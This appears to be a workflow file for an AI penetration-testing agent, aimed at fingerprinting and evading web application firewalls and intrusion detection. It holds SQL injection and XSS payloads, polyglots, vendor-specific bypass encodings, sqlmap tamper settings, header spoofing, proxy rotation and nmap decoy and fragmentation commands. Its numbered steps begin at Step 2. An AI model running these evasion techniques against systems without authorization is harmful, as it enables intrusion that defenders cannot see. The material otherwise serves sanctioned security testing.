# WAF/IDS Evasion Workflow

Identifies, fingerprints, and bypasses web application firewalls and intrusion detection systems during authorized security assessments.

## Trigger Phrases

- "WAF bypass"
- "WAF evasion"
- "bypass the WAF"
- "evade detection"
- "WAF fingerprint"
- "bypass firewall"

## Purpose

1. Fingerprint WAF vendor and version from HTTP response characteristics
2. Select appropriate bypass techniques based on WAF type
3. Configure testing tools with evasion-optimized settings
4. Verify bypass effectiveness before proceeding with vulnerability testing

## Prerequisites

- Authorized security assessment engagement
- Target URL(s) identified
- Initial reconnaissance complete (recommended)


## Step 2: WAF Fingerprinting

Detect WAF type via HTTP response analysis.

**Primary tool — wafw00f:**
```bash
wafw00f {TARGET_URL} -a
```

**Manual fingerprinting (if wafw00f unavailable):**
Send benign request and malicious request, compare responses:
```bash
# Benign baseline
curl -s -o /dev/null -w "%{http_code}" -D- {TARGET_URL}/

# Trigger WAF with SQLi
curl -s -o /dev/null -w "%{http_code}" -D- "{TARGET_URL}/?id=1' OR 1=1--"

# Trigger WAF with XSS
curl -s -o /dev/null -w "%{http_code}" -D- "{TARGET_URL}/?q=<script>alert(1)</script>"
```

**Fingerprint Matrix:**

| WAF | Detection Headers | Response Patterns | Cookies |
|-----|------------------|-------------------|---------|
| CloudFlare | `cf-ray`, `server: cloudflare` | Challenge page with `/cdn-cgi/` | `__cfduid`, `cf_clearance` |
| AWS WAF | `x-amzn-requestid`, `x-amz-apigw-id` | 403 with generic body | — |
| Akamai | `server: AkamaiGHost` | Reference ID in error page | `akamai_` prefixed |
| ModSecurity | — | Error containing `ModSecurity` | — |
| Imperva/Incapsula | `x-iinfo`, `x-cdn: Imperva` | Incapsula incident ID | `visid_incap_*`, `incap_ses_*` |
| F5 BIG-IP | `server: BigIP` | — | `BIGipServer*`, `TS*` |
| Sucuri | `server: Sucuri/Cloudproxy`, `x-sucuri-id` | Block page with sucuri.net | `sucuri_cloudproxy_*` |
| Barracuda | `server: Barracuda` | Barracuda branded block page | `barra_counter_session` |
| Fortinet FortiWeb | `server: FortiWeb` | Fortinet block page | `FORTIWAFSID` |
| Citrix NetScaler | `via: NS-CACHE` | `ns_af` block page | `NSC_*`, `citrix_ns_id` |

**Output:** WAF type, version (if detectable), confidence level

## Step 3: Payload Encoding & Obfuscation

Select encoding techniques based on WAF identified in Step 2.

### Universal Encoding Chains

| Technique | Example (SQLi) | When to Use |
|-----------|----------------|-------------|
| URL Encoding | `%27%20OR%201%3D1--` | First attempt |
| Double URL Encoding | `%2527%2520OR%25201%253D1--` | If single encoding blocked |
| Unicode Normalization | `＇ OR １＝１--` (fullwidth) | CloudFlare, Akamai |
| HTML Entity | `&#39; OR 1=1--` | Input reflected in HTML |
| Mixed Case | `uNiOn SeLeCt` | ModSecurity CRS, AWS WAF |
| Comment Insertion | `UN/**/ION SEL/**/ECT` | ModSecurity, AWS WAF |
| Null Byte | `%00' OR 1=1--` | Legacy WAFs |

### WAF-Specific Bypasses

**CloudFlare:**
- Unicode normalization: `%u0027` for quote
- Chunked transfer encoding for large payloads
- HTTP/2 header case sensitivity exploitation

**AWS WAF:**
- Comment insertion: `UN/**/ION SEL/**/ECT`
- URL-encoded newlines between keywords: `UNION%0aSELECT`
- JSON-based injection in API endpoints

**ModSecurity CRS:**
- At PL1: HPP, keyword splitting with comments
- MySQL version comments: `/*\!50000UNION*/`
- Alternative syntax: `HAVING` instead of `WHERE`

**Imperva:**
- Large Cookie headers to cause rule skip
- Chunked transfer encoding
- Double URL encode + case variation

**F5 BIG-IP ASM:**
- Parameter pollution (duplicate params)
- Content-Type manipulation
- Non-standard Content-Type with valid payload

### Polyglot Payloads

**SQLi Polyglot:**
```
1'AND(1)=(1)--+-/*'AND(1)=(1)--+-*/AND(1)=(1)--+-
```

**XSS Polyglot:**
```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//
```

See `WafEvasionReference.md` for the full payload catalog.

## Step 4: Rate Limiting Evasion

### Request Throttling
```bash
# ffuf with rate limiting
ffuf -rate 10 -p 1.0-3.0 ...

# sqlmap with delay
sqlmap --delay=3 --time-sec=10 ...
```

### Header Rotation
```bash
# X-Forwarded-For rotation (only works if WAF trusts this header)
-H "X-Forwarded-For: $(shuf -i 1-254 -n 1).$(shuf -i 1-254 -n 1).$(shuf -i 1-254 -n 1).$(shuf -i 1-254 -n 1)"
```

### Session Rotation
- Create new sessions after N requests
- Clear cookies between rotations
- Use different auth tokens if available

### IP Rotation
```bash
# SOCKS5 proxy
curl --socks5 {proxy}:{port} {TARGET_URL}

# Rotating proxy with ffuf
ffuf -x socks5://{rotating_proxy}:{port} ...

# proxychains
proxychains -q curl {TARGET_URL}
```

### Connection Strategy
- **Keep-Alive**: Fewer TCP handshakes, less network log noise
- **Close**: Harder to correlate requests, more TCP events
- **HTTP/2 Multiplexing**: Single connection, low network footprint

## Step 5: IDS/IPS Evasion for Scanning

### IP Fragmentation
```bash
nmap -f {TARGET}                    # 8-byte fragments
nmap --mtu 24 {TARGET}             # Custom MTU
```

### Timing-Based Evasion
```bash
nmap -T0 {TARGET}                   # 5 min between probes
nmap -T1 {TARGET}                   # 15 sec between probes
nmap -T2 {TARGET}                   # 0.4 sec between probes
```

### Protocol-Level Evasion
- HTTP method variations (PUT, PATCH, custom methods)
- Chunked transfer encoding to split payloads:
  ```
  Transfer-Encoding: chunked

  4\r\n
  <scr\r\n
  4\r\n
  ipt>\r\n
  0\r\n
  ```
- Content-Type manipulation
- HTTP Parameter Pollution (URL vs body)

### Decoy Techniques
```bash
nmap -D RND:5 {TARGET}             # Random decoy IPs
nmap -sI {ZOMBIE} {TARGET}         # Idle scan
```

## Step 6: Tool Configuration for Evasion

### ffuf
```bash
ffuf -u {TARGET_URL}/FUZZ -w {WORDLIST} \
  -rate 10 -t 1 -p 2.0-5.0 \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" \
  -ac -mc 200,301,302,403
```

### sqlmap
```bash
sqlmap -u "{TARGET_URL}" \
  --random-agent --delay=3 --time-sec=10 \
  --tamper={TAMPER} --technique=T \
  --level=2 --risk=1 --batch
```

**Tamper selection by WAF:**

| WAF | Recommended Tampers |
|-----|-------------------|
| CloudFlare | `charunicodeescape,between,randomcase` |
| AWS WAF | `space2comment,randomcase,between` |
| ModSecurity CRS | `space2comment,randomcase,between,percentage` |
| Imperva | `charencode,chardoubleencode,randomcase` |
| F5 BIG-IP | `space2mssqlblank,randomcase,multiplespaces` |
| Akamai | `space2comment,between,charunicodeescape` |
| Generic/Unknown | `between,randomcase,space2comment` |

### nuclei
```bash
nuclei -u {TARGET_URL} -rl 5 -c 1 -timeout 15 \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" \
  -severity critical,high
```

### nmap
```bash
nmap -sS -T2 --scan-delay 5s --max-retries 1 \
  --max-rate 10 -Pn --randomize-hosts -f \
  --data-length 24 -D RND:3 {TARGET}
```

### Burp Suite
- Throttle: 1 request/3000ms
- Upstream proxy: rotating proxy
- Session handling: auto-rotate User-Agent
- Match & Replace: encoding transforms
- Intruder resource pool: max 1 concurrent, 3000-5000ms delay

## Step 7: Bypass Verification

### 1. Confirm Block (No Evasion)
```bash
curl -v "{TARGET_URL}/?id=1' UNION SELECT 1,2,3--"
# Expected: 403, block page, or WAF error
```

### 2. Confirm Bypass (With Evasion)
```bash
curl -v "{TARGET_URL}/?id=1%27%20UN/**/ION%20SEL/**/ECT%201,2,3--"
# Expected: 200 or application response (not WAF block)
```

### 3. Document Results
For each bypass attempt, record:
- Payload (original and encoded)
- WAF response without evasion
- Response with evasion
- Evasion technique used
- Effectiveness: Confirmed / Partial / Failed

### 4. Iterate if Failed
1. Try different encoding chains
2. Try different delivery methods (GET→POST, URL→body)
3. Try different payload types (time-based instead of UNION)
4. Try chunked transfer encoding
5. Combine multiple techniques

## Integration Notes

- When invoked from RunAssessment orchestrator, output to `{engagement_dir}/testing/waf-evasion/`
- When standalone, output to console
- If WAF detected during other workflows, reference this workflow
- See `WafEvasionReference.md` for full payload catalog
